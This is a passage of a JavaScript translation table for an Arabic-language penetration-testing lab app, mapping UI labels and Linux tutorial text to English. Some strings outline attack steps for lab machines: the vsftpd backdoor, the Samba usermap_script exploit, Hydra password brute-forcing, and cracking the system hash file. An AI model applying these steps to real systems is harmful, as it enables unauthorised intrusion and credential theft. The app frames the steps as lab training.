    'افحص دلوقت': 'Scan now', 'هات آخر فحص من اللاب': 'Fetch last laptop scan',
    'أو الصق نتيجة Nmap': 'Or paste Nmap output',
    'الصق محتوى ملف XML اللي طلع من Nmap، أو ارفع الملف، وهنحلل الخدمات والمخاطر.':
      'Paste the XML file from Nmap, or upload it, and we will analyze services and risks.',
    'رفع ملف XML': 'Upload XML file', 'جرّب فحص جاهز': 'Try a sample scan',
    'حلّل الفحص': 'Analyze scan',
    'ابحث عن أمر أو أداة...': 'Search a command or tool...',
    'كل الأدوات': 'All tools',
    'مفيش أوامر مطابقة. جرّب كلمة تانية.': 'No matching commands. Try another word.',
    'الأوامر دي للاب بتاعك بس. الـIP اللي فيها بيتبدل بعنوان ماشين اللاب.':
      'These commands are for your lab only. The IP is replaced with your lab machine address.',
    'إنشاء خزنة': 'Create vault', 'فتح الخزنة': 'Open vault',
    'اقفل الخزنة': 'Lock vault', 'كلمة مرور الخزنة': 'Vault password',
    'كلمة مرور جديدة للخزنة': 'New vault password',
    'تأكيد كلمة المرور': 'Confirm password',
    'خزنة لملحوظاتك وكلمات مرور اللاب، مشفرة بـAES-256. كلمة المرور ما بتتخزنش، ولو نسيتها البيانات مش هترجع.':
      'A vault for your notes and lab passwords, encrypted with AES-256. The password is never stored; if you forget it, the data cannot be recovered.',
    'الخزنة مقفولة. اكتب كلمة المرور عشان تفتحها.':
      'The vault is locked. Enter the password to open it.',
    '+ ملحوظة سرية': '+ Secret note',
    'لسه مفيش ملحوظات سرية.': 'No secret notes yet.',
    'نسخة احتياطية مشفرة': 'Encrypted backup',
    'رفاعي': 'Refaey',
    'ده مكاني في البرنامج. كلمني في الشات وقولي عايز تضيف إيه، وأنا أضيفه هنا ويوصلك تحديث لوحده من غير ما تثبت حاجة.':
      'This is my corner in the app. Talk to me in chat, tell me what to add, and it will arrive here as an automatic update.',
    'نسخة الواجهة': 'Interface version',
    'شيّك على تحديثات رفاعي': 'Check for Refaey updates',
    'محتاج مساعدة؟ كلمني واتساب': 'Need help? Message me on WhatsApp',
    'ابعتلي إيميل': 'Send me an email',
    'تواصل مع إبراهيم': 'Contact Ibrahim',
    'لو محتاج مساعدة في CyberLab أو عندك اقتراح، كلمني واتساب أو ابعتلي إيميل.':
      'If you need help with CyberLab or have a suggestion, message me on WhatsApp or send me an email.',
    'اللغة': 'Language', 'العربية': 'Arabic', 'English': 'English',
    'اختار لغة الواجهة. محتوى الماشينز التعليمي بالعربي.':
      'Choose the interface language. Educational machine content is in Arabic.',
    'المظهر': 'Appearance', 'اللون': 'Theme', 'الجرافيك': 'Graphics',
    'ماتريكس': 'Matrix', 'أسود وخضار تيرمينال': 'Black and terminal green',
    'كالي': 'Kali', 'أزرق وبنفسجي غامق': 'Dark blue and violet',
    'هاك ذا بوكس': 'Hack The Box', 'أخضر على كحلي غامق': 'Green on dark navy',
    'تراي هاك مي': 'TryHackMe', 'أحمر وكحلي': 'Red and navy',
    'إف سوسايتي': 'fsociety', 'أسود وأحمر صريح': 'Black and bold red',
    'سايبربانك': 'Cyberpunk', 'نيون سماوي وماجنتا': 'Cyan and magenta neon',
    'فريق الدفاع SOC': 'SOC Blue Team', 'أزرق دفاعي هادي': 'Calm defensive blue',
    'كهرماني تيرمينال': 'Terminal Amber', 'أسود وكهرماني قديم': 'Black and retro amber',
    'ثيمات السايبر والجرافيك': 'Cyber themes and graphics', 'القائمة': 'Menu',
    'اقفل القائمة': 'Close menu', 'افتح القائمة': 'Open menu', 'إنجازاتي': 'Achievements',
    'خفيف': 'Low', 'متوازن': 'Balanced', 'عالي': 'High',
    'حركات وجزئيات أقل عشان الأجهزة الضعيفة ما تسخنش.':
      'Fewer particles and motion so weak devices stay cool.',
    'التوازن الطبيعي بين الشكل والأداء.': 'The natural balance of looks and performance.',
    'كل الحركات والجزئيات بكامل قوتها.': 'All motion and particles at full power.',
    'بياناتك': 'Your data',
    'البيانات بتتحفظ على الجهاز ده بس. الخزنة بتفضل مشفرة حتى في النسخة الاحتياطية.':
      'Data is stored on this device only. The vault stays encrypted even in backups.',
    'تصدير نسخة احتياطية': 'Export backup', 'استيراد نسخة': 'Import backup',
    'حذف كل البيانات': 'Delete all data',
    'حفظ': 'Save', 'إلغاء': 'Cancel', 'إضافة': 'Add', 'رجوع': 'Back',
    'اسم الماشين': 'Machine name', 'نظام التشغيل': 'Operating system',
    'الصعوبة': 'Difficulty', 'ملحوظات': 'Notes',
    'الخدمات (خدمة في كل سطر: بورت/بروتوكول اسم إصدار)':
      'Services (one per line: port/protocol name version)',
    'توليد خطوات هجوم من الخدمات دي': 'Generate attack steps from these services',
    'عنوان الخطوة': 'Step title', 'القسم / الـplaybook': 'Section / playbook',
    'الأمر': 'Command', 'النتيجة المتوقعة': 'Expected result',
    'العنوان': 'Title', 'المحتوى': 'Content',
    'تقرير اللاب': 'Lab report', 'نسخ التقرير': 'Copy report',
    'تنزيل التقرير': 'Download report', 'احفظه في الخزنة': 'Save to vault',
    'إغلاق': 'Close', 'نقاطك': 'Your score', 'حليت': 'Solved',
    'تحدية': 'challenges', 'تلميح': 'Hint', 'اقفل التلميح': 'Close hint',
    'سلّم العلم': 'Submit flag', 'اتحلت ✓': 'Solved ✓', 'نقطة': 'points',
    'ترميز': 'Encoding', 'شبكات': 'Networking', 'ويب': 'Web',
    'كلمات مرور': 'Passwords',
    'تحويل لماشين لاب': 'Convert to lab machine',
    'مفيش نتائج فحص لسه. الصق XML أو جرّب الفحص الجاهز.':
      'No scan results yet. Paste XML or try the sample scan.',
    'أجهزة لقيناها': 'Hosts found', 'بورت مفتوح': 'open ports',
    'مخاطر عالية': 'high risks',
    'تم الحفظ': 'Saved', 'تم النسخ': 'Copied',
    'انت على آخر نسخة': 'You are on the latest version',
    'وصل تحديث جديد': 'A new update arrived'
  };
  Object.assign(I18N_EN, {"استطلاع وفحص (Recon)": "Reconnaissance and scanning (Recon)", "اكتشاف الجهاز والتأكد إنه شغال": "Discover the device and confirm it is up", "ردود ICMP يعني الجهاز صاحي على الشبكة": "ICMP replies mean the device is alive on the network", "فحص سريع لأهم البورتات": "Quick scan of the most important ports", "قائمة بالبورتات المفتوحة الشائعة": "A list of common open ports", "فحص شامل بالإصدارات ونظام التشغيل": "Full scan with versions and operating system", "اسم وإصدار كل خدمة، وده اللي بيحدد الهجوم المناسب": "The name and version of each service — that is what decides the right attack", "حفظ نتيجة الفحص ملف عشان تستوردها هنا": "Save the scan result to a file to import it here", "ملف scan.xml تستورده في قسم الفحص في CyberLab": "A scan.xml file to import in the Scan section of CyberLab", "فحص SYN بـHping لبورت معين": "SYN scan with Hping for a specific port", "SA يعني البورت مفتوح، RA يعني مقفول": "SA means the port is open, RA means closed", "التأكد من إصدار vsftpd": "Verify the vsftpd version", "لازم يظهر vsftpd 2.3.4 بالظبط، دي النسخة اللي فيها الباب الخلفي": "It must show exactly vsftpd 2.3.4 — that is the version with the backdoor", "فتح Metasploit": "Open Metasploit", "تظهر واجهة msf6 >": "The msf6 > prompt appears", "اختيار الـExploit": "Select the exploit", "تحديد الهدف": "Set the target", "تشغيل الهجوم": "Run the attack", "جلسة Shell مفتوحة على الجهاز": "An open shell session on the device", "التأكد من الصلاحيات": "Check your privileges", "root يعني نجحت بأعلى صلاحية": "root means you succeeded with the highest privilege", "معرفة إصدار Samba": "Find the Samba version", "Samba 3.0.x هي النسخ المصابة بـusermap_script": "Samba 3.0.x versions are vulnerable to usermap_script", "جلسة على الجهاز بصلاحيات root غالبًا": "A session on the device, usually with root privileges", "Hydra على SSH (كلمات مرور ضعيفة)": "Hydra against SSH (weak passwords)", "اعمل ملف اليوزرز بنفسك": "Create the usernames file yourself", "اكتب يوزر في كل سطر، واحفظ بـCtrl+O وبعدين Ctrl+X": "Write one username per line, save with Ctrl+O then Ctrl+X", "اعمل ملف كلمات المرور بنفسك": "Create the passwords file yourself", "كلمة مرور في كل سطر": "One password per line", "هجوم Hydra على SSH": "Hydra attack against SSH", "سطر فيه login وpassword يعني لقيت بيانات دخول صح": "A line with login and password means you found valid credentials", "الدخول بالبيانات اللي لقيتها": "Log in with the credentials you found", "استبدل USER باليوزر اللي ظهر في نتيجة Hydra": "Replace USER with the username shown in the Hydra result", "Hydra على FTP": "Hydra against FTP", "تجربة دخول Anonymous الأول": "Try anonymous login first", "جرّب يوزر anonymous وباسورد فاضي أو أي إيميل": "Try username anonymous with an empty password or any email", "هجوم Hydra على FTP": "Hydra attack against FTP", "بيانات دخول صح لو ظهرت في النتيجة": "Valid credentials if they appear in the result", "MySQL ببيانات ضعيفة": "MySQL with weak credentials", "تجربة دخول root من غير باسورد": "Try logging in as root with no password", "لو دخلت على طول فدي ثغرة إعدادات خطيرة": "If you get in right away, that is a serious configuration flaw", "أو من Metasploit": "Or from Metasploit", "تحديد الهدف وتشغيل الفحص": "Set the target and run the scan", "نتيجة فيها بيانات دخول ناجحة": "A result containing successful credentials", "PostgreSQL ببيانات ضعيفة": "PostgreSQL with weak credentials", "فحص بيانات الدخول من Metasploit": "Check credentials from Metasploit", "فتح صفحة المدير في المتصفح": "Open the manager page in the browser", "صفحة تسجيل دخول المدير": "The manager login page", "تجربة بيانات افتراضية": "Try default credentials", "أشهر بيانات افتراضية، جرّب كمان admin/admin": "The most famous default credentials; also try admin/admin", "أو فحص من Metasploit": "Or scan from Metasploit", "تحديد الهدف والتشغيل": "Set the target and run", "جلسة Shell": "A shell session", "VNC بباسورد ضعيف": "VNC with a weak password", "فحص باسورد VNC من Metasploit": "Check the VNC password from Metasploit", "على Metasploitable الباسورد المشهور هو password": "On Metasploitable, the famous password is password", "ما بعد الاختراق (Post-Exploitation)": "Post-Exploitation", "أنا مين وصلاحياتي إيه": "Who am I and what are my privileges?", "معلومات النظام": "System information", "اليوزرز على الجهاز": "The users on the device", "ملف الهاشات (محتاج root)": "The hashes file (needs root)", "انسخ سطر اليوزر عشان تكسره بـJohn": "Copy the user's line to crack it with John", "كسر الهاش بـJohn": "Crack the hash with John", "اعمل hash.txt بنفسك بـnano وحط فيه سطر الهاش": "Create hash.txt yourself with nano and put the hash line in it", "عرض النتيجة": "Show the result", "الباسورد ظاهر جنب اليوزر": "The password appears next to the user", "اكتشاف أجهزة الشبكة": "Discover network devices", "مين صاحي على الشبكة": "Who is alive on the network", "فحص سريع": "Quick scan", "أهم 100 بورت": "The top 100 ports", "فحص شامل بالإصدارات": "Full scan with versions", "إصدار كل خدمة ونظام التشغيل": "The version of each service and the operating system", "فحص كل البورتات": "Scan all ports", "كل الـ65535 بورت، بياخد وقت": "All 65535 ports; it takes time", "فحص عدواني": "Aggressive scan", "إصدارات + نظام + سكربتات + traceroute": "Versions + OS + scripts + traceroute", "حفظ النتيجة XML": "Save the result as XML", "لاستيرادها في CyberLab": "To import it into CyberLab", "بينج ICMP": "ICMP ping", "الجهاز صاحي؟": "Is the device alive?", "فحص SYN لبورت": "SYN scan of a port", "SA مفتوح، RA مقفول": "SA open, RA closed", "فحص UDP": "UDP scan", "لبورتات UDP زي DNS": "For UDP ports like DNS", "فتح الكونسول": "Open the console", "بحث عن موديول": "Search for a module", "غيّر كلمة البحث حسب الخدمة": "Change the search term depending on the service", "اختيار موديول": "Select a module", "عرض الإعدادات": "Show the settings", "إيه المطلوب قبل التشغيل": "What is required before running", "تشغيل": "Run", "أو exploit": "Or exploit", "الجلسات المفتوحة": "Open sessions", "هجوم SSH": "SSH attack", "اعمل الملفين بنفسك بـnano": "Create both files yourself with nano", "هجوم FTP": "FTP attack", "يوزر واحد معروف": "One known username", "-l ليوزر واحد، -L لملف يوزرز": "-l for a single user, -L for a usernames file", "كسر هاش": "Crack a hash", "اعمل hash.txt بنفسك بـnano": "Create hash.txt yourself with nano", "عرض اللي اتكسر": "Show what was cracked", "هاش SHA-256 لملف": "SHA-256 hash of a file", "أو md5sum": "Or md5sum", "تشفير ملف AES-256": "Encrypt a file with AES-256", "هيطلب كلمة مرور": "It will ask for a password", "فك تشفير ملف": "Decrypt a file", "أنا مين": "Who am I", "البورتات المستمعة": "Listening ports", "على جهازك أو بعد الدخول": "On your device or after logging in", "أنا فين دلوقت": "Where am I now", "المسار الكامل للمجلد الحالي": "The full path of the current directory", "عرض ملفات المجلد": "List directory files", "كل الملفات بما فيها المخفية، بالتفاصيل": "All files including hidden ones, with details", "عرض مرتب بالأحدث": "List sorted by newest", "الأحدث فوق": "Newest on top", "عرض بأحجام مقروءة": "List with human-readable sizes", "KB وMB بدل البايت": "KB and MB instead of bytes", "دخول مجلد": "Enter a directory", "غيّر المسار حسب مكانك": "Change the path depending on where you are", "رجوع خطوة لورا": "Go back one step", "المجلد اللي فوق": "The parent directory", "الرجوع للبيت": "Go back home", "مجلد المستخدم بتاعك": "Your user directory", "الرجوع للمكان اللي فات": "Go back to the previous location", "آخر مجلد كنت فيه": "The last directory you were in", "إنشاء مجلد": "Create a directory", "إنشاء مجلدات متداخلة": "Create nested directories", "بيعمل كل المستويات مرة واحدة": "Creates all levels at once", "إنشاء ملف فاضي": "Create an empty file", "أو تحديث وقت تعديله لو موجود": "Or update its modification time if it exists", "نسخ ملف": "Copy a file", "نسخ مجلد كامل": "Copy a whole directory", "-r يعني بكل اللي جواه": "-r means with everything inside it", "نقل أو إعادة تسمية": "Move or rename", "نفس الأمر للنقل والتسمية": "The same command for moving and renaming", "حذف ملف": "Delete a file", "مفيش سلة مهملات، خلي بالك": "There is no recycle bin — be careful", "حذف مجلد بكل اللي فيه": "Delete a directory with everything in it", "خطير: بيمسح من غير ما يسأل": "Dangerous: deletes without asking", "شجرة المجلدات": "Directory tree", "عرض مرئي لمستويين": "A visual view of two levels", "نوع الملف الحقيقي": "The file's real type", "بيقولك نوعه من محتواه مش اسمه": "It tells you the type from its content, not its name", "حجم مجلد": "Directory size", "الحجم الكلي بشكل مقروء": "The total size in readable form", "لينك رمزي": "Symbolic link", "اختصار لملف أو مجلد": "A shortcut to a file or directory", "عرض ملف كامل": "Show a whole file", "للملفات الصغيرة": "For small files", "عرض بأرقام أسطر": "Show with line numbers", "تصفح ملف طويل": "Browse a long file", "q للخروج، / للبحث جواه": "q to quit, / to search inside it", "أول 20 سطر": "The first 20 lines", "آخر 20 سطر": "The last 20 lines", "متابعة ملف لايف": "Follow a file live", "مفيد مع اللوجز، Ctrl+C للوقف": "Useful with logs; Ctrl+C to stop", "تحرير بـnano": "Edit with nano", "Ctrl+O حفظ، Ctrl+X خروج": "Ctrl+O to save, Ctrl+X to exit", "تحرير بـvim": "Edit with vim", "i للكتابة، Esc وبعدين :wq حفظ وخروج": "i to type, Esc then :wq to save and quit", "عدد الأسطر والكلمات": "Count lines and words", "-l أسطر، -w كلمات، -c حروف": "-l lines, -w words, -c characters", "كتابة نص في ملف": "Write text to a file", "> بيكتب من الأول ويمسح القديم": "> writes from the start and erases the old content", "إضافة سطر لملف": "Append a line to a file", ">> بيضيف في الآخر": ">> appends at the end", "مقارنة ملفين": "Compare two files", "بيوريك الفروق سطر بسطر": "Shows you the differences line by line", "البحث عن ملف بالاسم": "Search for a file by name", "ابحث في /home عن ملفات txt": "Search /home for txt files", "ملفات اتعدلت النهاردة": "Files modified today", "آخر 24 ساعة": "The last 24 hours", "ملفات كبيرة": "Large files", "أكبر من 100 ميجا": "Bigger than 100 MB", "بحث جوه الملفات": "Search inside files", "كل الملفات اللي فيها الكلمة": "All files containing the word", "بحث من غير حساسية حروف": "Case-insensitive search", "بحث برقم السطر": "Search with line numbers", "مكان برنامج": "Location of a program", "المسار الكامل للأمر": "The full path of the command", "أماكن ملفات برنامج": "Locations of a program's files", "بحث سريع في قاعدة البيانات": "Fast search in the database", "أسرع من find بس محتاج updatedb": "Faster than find, but needs updatedb", "تحديث قاعدة locate": "Update the locate database", "عرض الصلاحيات": "Show permissions", "r قراءة، w كتابة، x تنفيذ": "r read, w write, x execute", "إعطاء صلاحية تنفيذ": "Grant execute permission", "عشان تشغّل سكربت": "So you can run a script", "صلاحيات بالأرقام": "Permissions by numbers", "7=كل حاجة، 5=قراءة وتنفيذ، 4=قراءة بس": "7 = everything, 5 = read and execute, 4 = read only", "صلاحيات خاصة بالمالك بس": "Owner-only permissions", "للملفات الحساسة زي مفاتيح SSH": "For sensitive files like SSH keys", "تغيير المالك": "Change owner", "تغيير مالك مجلد كامل": "Change owner of an entire folder", "تشغيل كـroot": "Run as root", "صلاحيات المدير لأمر واحد": "Admin privileges for a single command", "دخول كـroot": "Log in as root", "جلسة كاملة كمدير، خلي بالك": "A full session as admin — be careful", "أنا أقدر أعمل إيه بـsudo": "What can I do with sudo", "الأوامر المسموحة ليك": "Commands you're allowed to run", "ملفات بصلاحية SUID": "Files with SUID permission", "مهم في فحص الأمان ورفع الصلاحيات": "Important for security checks and privilege escalation", "تفاصيل المستخدم": "User details", "الـUID والمجموعات": "The UID and groups", "مين داخل دلوقت": "Who is logged in now", "الجلسات الحالية": "Current sessions", "آخر دخولات": "Recent logins", "تاريخ تسجيل الدخول": "Login history", "كل المستخدمين": "All users", "حسابات النظام": "System accounts", "المجموعات": "Groups", "إضافة مستخدم": "Add a user", "بيعمل مجلد بيت وكلمة مرور": "Creates a home folder and password", "حذف مستخدم": "Delete a user", "تغيير كلمة مرور": "Change password", "كلمتك انت، أو sudo passwd user لغيرك": "Your own password, or sudo passwd user for someone else", "إضافة مستخدم لمجموعة": "Add a user to a group", "مثال: مجموعة sudo": "Example: the sudo group", "مجموعات مستخدم": "A user's groups", "كل العمليات": "All processes", "كل اللي شغال على الجهاز": "Everything running on the machine", "عملياتي أنا": "My own processes", "مراقبة لايف": "Live monitoring", "q للخروج": "q to quit", "مراقبة أجمل": "Nicer monitoring", "لو متثبت": "If installed", "قتل عملية برقمها": "Kill a process by its number", "غيّر PID برقم العملية": "Replace PID with the process number", "قتل بالقوة": "Force kill", "آخر حل": "Last resort", "قتل بالاسم": "Kill by name", "تشغيل في الخلفية": "Run in the background", "ويرجعلك التيرمينال": "And gives you the terminal back", "مهام الخلفية": "Background jobs", "رجوع مهمة للمقدمة": "Bring a job to the foreground", "حالة خدمة": "Service status", "غيّر اسم الخدمة": "Replace the service name", "تشغيل خدمة": "Start a service", "إيقاف خدمة": "Stop a service", "إعادة تشغيل خدمة": "Restart a service", "تشغيل تلقائي مع الإقلاع": "Start automatically at boot", "لوجز خدمة": "Service logs", "متابعة لايف": "Follow live", "عنوان IP بتاعي": "My IP address", "كل كروت الشبكة وعناوينها": "All network cards and their addresses", "IP بشكل مختصر": "IP in short form", "جدول التوجيه": "Routing table", "البوابة الافتراضية": "The default gateway", "بينج جهاز": "Ping a machine", "النت واصل؟": "Is the internet reachable?", "بينج اسم موقع": "Ping a website name", "بيختبر DNS كمان": "Tests DNS too", "ترجمة اسم لعنوان": "Resolve a name to an address", "أو dig google.com": "Or dig google.com", "مين فاتح بورتات على الجهاز": "Who has ports open on the machine", "الاتصالات الحالية": "Current connections", "تنزيل ملف": "Download a file", "جلب محتوى رابط": "Fetch a URL's content", "حفظ رابط في ملف": "Save a URL to a file", "هيدرز بس": "Headers only", "حالة السيرفر ونوعه": "Server status and type", "مسار الحزم لموقع": "Packet route to a site", "جدول ARP": "ARP table", "الأجهزة المعروفة على الشبكة المحلية": "Known devices on the local network", "إعدادات DNS": "DNS settings", "اسم الجهاز": "Hostname", "تحديث قائمة الحزم": "Update the package list", "أول خطوة دايمًا في ديبيان/أوبونتو": "Always the first step on Debian/Ubuntu", "ترقية النظام": "Upgrade the system", "تثبيت برنامج": "Install a program", "غيّر اسم البرنامج": "Replace the program name", "حذف برنامج": "Remove a program", "حذف مع الإعدادات": "Remove with its settings", "تنظيف الحزم الزايدة": "Clean up extra packages", "بحث عن حزمة": "Search for a package", "معلومات حزمة": "Package information", "حزم متثبتة": "Installed packages", "تثبيت ملف deb": "Install a .deb file", "وبعدها sudo apt install -f لو في نقص": "Then sudo apt install -f if anything is missing", "مساحة الأقراص": "Disk space", "المستخدم والفاضي لكل قسم": "Used and free space for each partition", "أكبر مجلدات هنا": "Biggest folders here", "مين واكل المساحة": "What's eating the space", "الأقراص والأقسام": "Disks and partitions", "شجرة الأقراص": "Disk tree", "تفاصيل الأقراص": "Disk details", "تركيب قسم": "Mount a partition", "فك تركيب": "Unmount", "الرام والسواب": "RAM and swap", "الذاكرة المستخدمة والفاضية": "Used and free memory", "معلومات المعالج": "CPU information", "أجهزة USB": "USB devices", "أجهزة PCI": "PCI devices", "ضغط مجلد tar.gz": "Compress a folder as tar.gz", "فك tar.gz": "Extract tar.gz", "عرض محتويات أرشيف": "List archive contents", "من غير فك": "Without extracting", "ضغط zip": "Compress as zip", "فك zip": "Extract zip", "ضغط ملف واحد": "Compress a single file", "بيبقى file.txt.gz": "Becomes file.txt.gz", "فك gzip": "Extract gzip", "استخراج عمود": "Extract a column", "أول عمود من كل سطر": "The first column of each line", "استبعاد أسطر": "Exclude lines", "كل الأسطر ما عدا اللي فيها الكلمة": "All lines except those containing the word", "عدّ الأسطر المطابقة": "Count matching lines", "استبدال نص": "Replace text", "بيعرض النتيجة، ضيف -i للحفظ في الملف": "Shows the result; add -i to save it in the file", "ترتيب أسطر": "Sort lines", "ترتيب رقمي": "Numeric sort", "إزالة المكرر": "Remove duplicates", "لازم ترتيب الأول": "Must sort first", "عدّ التكرارات": "Count occurrences", "الأكثر تكرارًا فوق": "Most frequent on top", "قص أعمدة بفاصل": "Cut columns by a delimiter", "أسماء المستخدمين بس": "Usernames only", "تحويل حروف صغيرة لكبيرة": "Convert lowercase to uppercase", "دمج أوامر ببايب": "Combine commands with a pipe", "| بيبعت ناتج أمر للي بعده": "| sends one command's output to the next", "عرض متغير": "Show a variable", "أو $USER و$PATH": "Or $USER and $PATH", "كل متغيرات البيئة": "All environment variables", "تعريف متغير": "Define a variable", "من غير مسافات حوالين =": "No spaces around =", "استخدام متغير": "Use a variable", "اختصار لأمر": "Shortcut for a command", "حطه في ~/.bashrc عشان يثبت": "Put it in ~/.bashrc to make it permanent", "تاريخ الأوامر": "Command history", "تكرار آخر أمر بـsudo": "Repeat the last command with sudo", "إعادة تحميل إعدادات الشل": "Reload shell settings", "بعد تعديل .bashrc": "After editing .bashrc", "مسح الشاشة": "Clear the screen", "أو Ctrl+L": "Or Ctrl+L", "مساعدة أمر": "Help for a command", "الدليل الكامل، q للخروج": "The full manual, q to quit", "مساعدة مختصرة": "Short help", "تشغيل سكربت": "Run a script", "أو ./script.sh بعد chmod +x": "Or ./script.sh after chmod +x", "جدولة مهام": "Schedule tasks", "مهام دورية تلقائية": "Automatic recurring tasks", "عرض مهام مجدولة": "Show scheduled tasks", "دخول جهاز تاني": "Log in to another machine", "غيّر اليوزر والعنوان": "Replace the user and address", "دخول ببورت مختلف": "Log in on a different port", "نسخ ملف لجهاز تاني": "Copy a file to another machine", "جلب ملف من جهاز تاني": "Fetch a file from another machine", "النقطة يعني هنا": "The dot means here", "مزامنة مجلد": "Sync a folder", "بينقل المتغير بس": "Transfers only what changed", "عمل مفتاح SSH": "Create an SSH key", "زوج مفاتيح للدخول من غير كلمة مرور": "A key pair for passwordless login", "نسخ مفتاحك للسيرفر": "Copy your key to the server", "بعدها الدخول بالمفتاح": "Then log in with the key", "نفق بورت": "Port tunnel", "بورت محلي يوصل لخدمة بعيدة": "A local port that reaches a remote service", "إصدار الكيرنل": "Kernel version", "كل معلومات النظام": "All system information", "توزيعة لينكس": "Linux distribution", "الاسم والإصدار": "Name and version", "الجهاز شغال من إمتى": "How long the machine has been running", "ومتوسط الحمل": "And the load average", "التاريخ والوقت": "Date and time", "تقويم الشهر": "Monthly calendar", "رسائل الكيرنل": "Kernel messages", "آخر رسائل الهاردوير": "Latest hardware messages", "آخر لوجز النظام": "Latest system logs", "إعادة تشغيل": "Reboot", "إطفاء": "Shutdown", "أو shutdown -h +10 بعد 10 دقايق": "Or shutdown -h +10 to shut down in 10 minutes", "ومين بيعمل إيه": "And who is doing what", "آخر محاولات دخول فاشلة": "Latest failed login attempts", "محاولات تخمين كلمات المرور": "Password guessing attempts", "بورتات مستمعة ومين فاتحها": "Listening ports and who opened them", "خدمات معرضة للشبكة": "Network-exposed services", "عمليات شغالة كـroot": "Processes running as root", "مهام مجدولة لكل المستخدمين": "Scheduled tasks for all users", "أماكن اختباء شائعة": "Common hiding places", "ملفات اتعدلت مؤخرًا": "Recently modified files", "تغييرات إعدادات حديثة": "Recent configuration changes", "حسابات بصلاحية root": "Accounts with root privileges", "لازم يبقى root بس": "It should only be root", "هاش ملف للتحقق": "Hash a file to verify it", "مقارنة بصمة الملف": "Compare the file fingerprint", "جدار الحماية UFW": "UFW firewall", "القواعد الحالية": "Current rules", "قواعد iptables": "iptables rules", "linux-🧭 التنقل والملفات": "linux-🧭 Navigation & Files", "🧭 التنقل والملفات": "🧭 Navigation & Files", "linux-📄 عرض وتحرير النصوص": "linux-📄 Viewing & Editing Text", "📄 عرض وتحرير النصوص": "📄 Viewing & Editing Text", "linux-🔍 البحث": "linux-🔍 Search", "🔍 البحث": "🔍 Search", "linux-🔐 الصلاحيات والملكية": "linux-🔐 Permissions & Ownership", "🔐 الصلاحيات والملكية": "🔐 Permissions & Ownership", "linux-👥 المستخدمين والمجموعات": "linux-👥 Users & Groups", "👥 المستخدمين والمجموعات": "👥 Users & Groups", "linux-⚙️ العمليات والخدمات": "linux-⚙️ Processes & Services", "⚙️ العمليات والخدمات": "⚙️ Processes & Services", "linux-🌐 الشبكة": "linux-🌐 Networking", "🌐 الشبكة": "🌐 Networking", "linux-📦 الحزم والتحديثات": "linux-📦 Packages & Updates", "📦 الحزم والتحديثات": "📦 Packages & Updates", "linux-💾 الأقراص والمساحة": "linux-💾 Disks & Space", "💾 الأقراص والمساحة": "💾 Disks & Space", "linux-🗜️ الضغط والأرشفة": "linux-🗜️ Compression & Archiving", "🗜️ الضغط والأرشفة": "🗜️ Compression & Archiving", "linux-✂️ فلترة النصوص": "linux-✂️ Text Filtering", "✂️ فلترة النصوص": "✂️ Text Filtering", "linux-🐚 الشل والمتغيرات": "linux-🐚 Shell & Variables", "🐚 الشل والمتغيرات": "🐚 Shell & Variables", "linux-🔑 SSH ونقل الملفات": "linux-🔑 SSH & File Transfer", "🔑 SSH ونقل الملفات": "🔑 SSH & File Transfer", "linux-🖥️ معلومات النظام": "linux-🖥️ System Information", "🖥️ معلومات النظام": "🖥️ System Information", "linux-🛡️ فحص أمان سريع": "linux-🛡️ Quick Security Check", "🛡️ فحص أمان سريع": "🛡️ Quick Security Check", "إيه هو التيرمينال؟": "What is the terminal?", "التيرمينال هو المكان اللي بتكلم فيه لينكس بالنص بدل الماوس. بتكتب أمر، تدوس Enter، وهو ينفذ ويرد عليك. كل أوامر الماشين دي بتتكتب هناك، وزر النسخ جنب كل أمر بيجهزهولك تلصقه على طول.": "The terminal is where you talk to Linux with text instead of a mouse. You type a command, press Enter, and it runs it and replies. Every command in this machine is typed there, and the copy button next to each command gets it ready to paste right away.", "الأمر بيتكون من إيه؟": "What is a command made of?", "أي أمر غالبًا 3 حتت: اسم الأمر، وبعده اختيارات تبدأ بشرطة (زي ‎-la‎)، وبعده الهدف (ملف أو مجلد). مثال: ‎ls -la /home‎ يعني اعرض كل ملفات مجلد home بالتفاصيل. الاختيارات بتغيّر طريقة شغل الأمر، مش الأمر نفسه.": "A command usually has 3 parts: the command name, then options starting with a dash (like -la), then the target (a file or folder). Example: ls -la /home means list all files in the home folder in detail. Options change how the command works, not the command itself.", "المسارات: مطلق ونسبي": "Paths: absolute and relative", "المسار المطلق يبدأ بـ/ من جذر النظام، زي ‎/etc/passwd‎. المسار النسبي من مكانك الحالي، زي ‎folder/file.txt‎. النقطة . يعني هنا، و.. يعني المجلد اللي فوق، و~ يعني مجلد البيت بتاعك.": "An absolute path starts with / from the root of the system, like /etc/passwd. A relative path starts from where you are now, like folder/file.txt. A dot . means here, .. means the folder above, and ~ means your home folder.", "إيه هي sudo؟": "What is sudo?", "sudo بتديك صلاحيات المدير (root) لأمر واحد. هتحتاجها في التثبيت وتعديل ملفات النظام. استخدمها بس لما الأمر يطلبها فعلًا، لأن الغلطة بصلاحيات المدير ممكن تبوّظ النظام.": "sudo gives you administrator (root) privileges for a single command. You'll need it for installing software and editing system files. Only use it when the command really needs it, because a mistake with admin privileges can break the system.", "أوامر خطيرة خلي بالك منها": "Dangerous commands to watch out for", "‎rm -rf‎ بيمسح من غير ما يسأل ومفيش تراجع. قبل أي حذف، اتأكد من المسار بـpwd وls. ومتشغّلش سكربت من النت على طول من غير ما تقراه.": "rm -rf deletes without asking, and there's no undo. Before deleting anything, check the path with pwd and ls. And don't run a script from the internet right away without reading it first.", "لو نسيت أمر أو اختياراته": "If you forget a command or its options", "اكتب ‎man‎ وبعده اسم الأمر (زي ‎man ls‎) يفتح الدليل الكامل، وq للخروج. أو ‎ls --help‎ لملخص سريع. وسهم فوق في الكيبورد بيرجع أوامرك اللي فاتت، وTab بيكمل أسماء الملفات لوحده.": "Type man followed by the command name (like man ls) to open the full manual, and press q to quit. Or ls --help for a quick summary. The up arrow brings back your previous commands, and Tab completes file names for you.", "خطة تعلم من الصفر": "A learning plan from zero", "ابدأ بقسم التنقل والملفات وجرّب كل أمر بإيدك، وبعده عرض النصوص والبحث، وبعده الصلاحيات والمستخدمين. بعد كده العمليات والشبكة، وسيب فحص الأمان للآخر. علّم على كل أمر جرّبته عشان تشوف تقدمك في حلقة الداشبورد.": "Start with the Navigation & Files section and try every command yourself, then Viewing Text and Search, then Permissions and Users. After that, Processes and Networking, and leave the security check for last. Mark each command you've tried so you can see your progress in the dashboard ring.", "📘 قبل ما تبدأ": "📘 Before you start", "القاعدة الذهبية": "The golden rule", "كل اللي هنا تطبقه على ماشينز اللاب بتاعتك بس (زي Metasploitable) أو بيئة 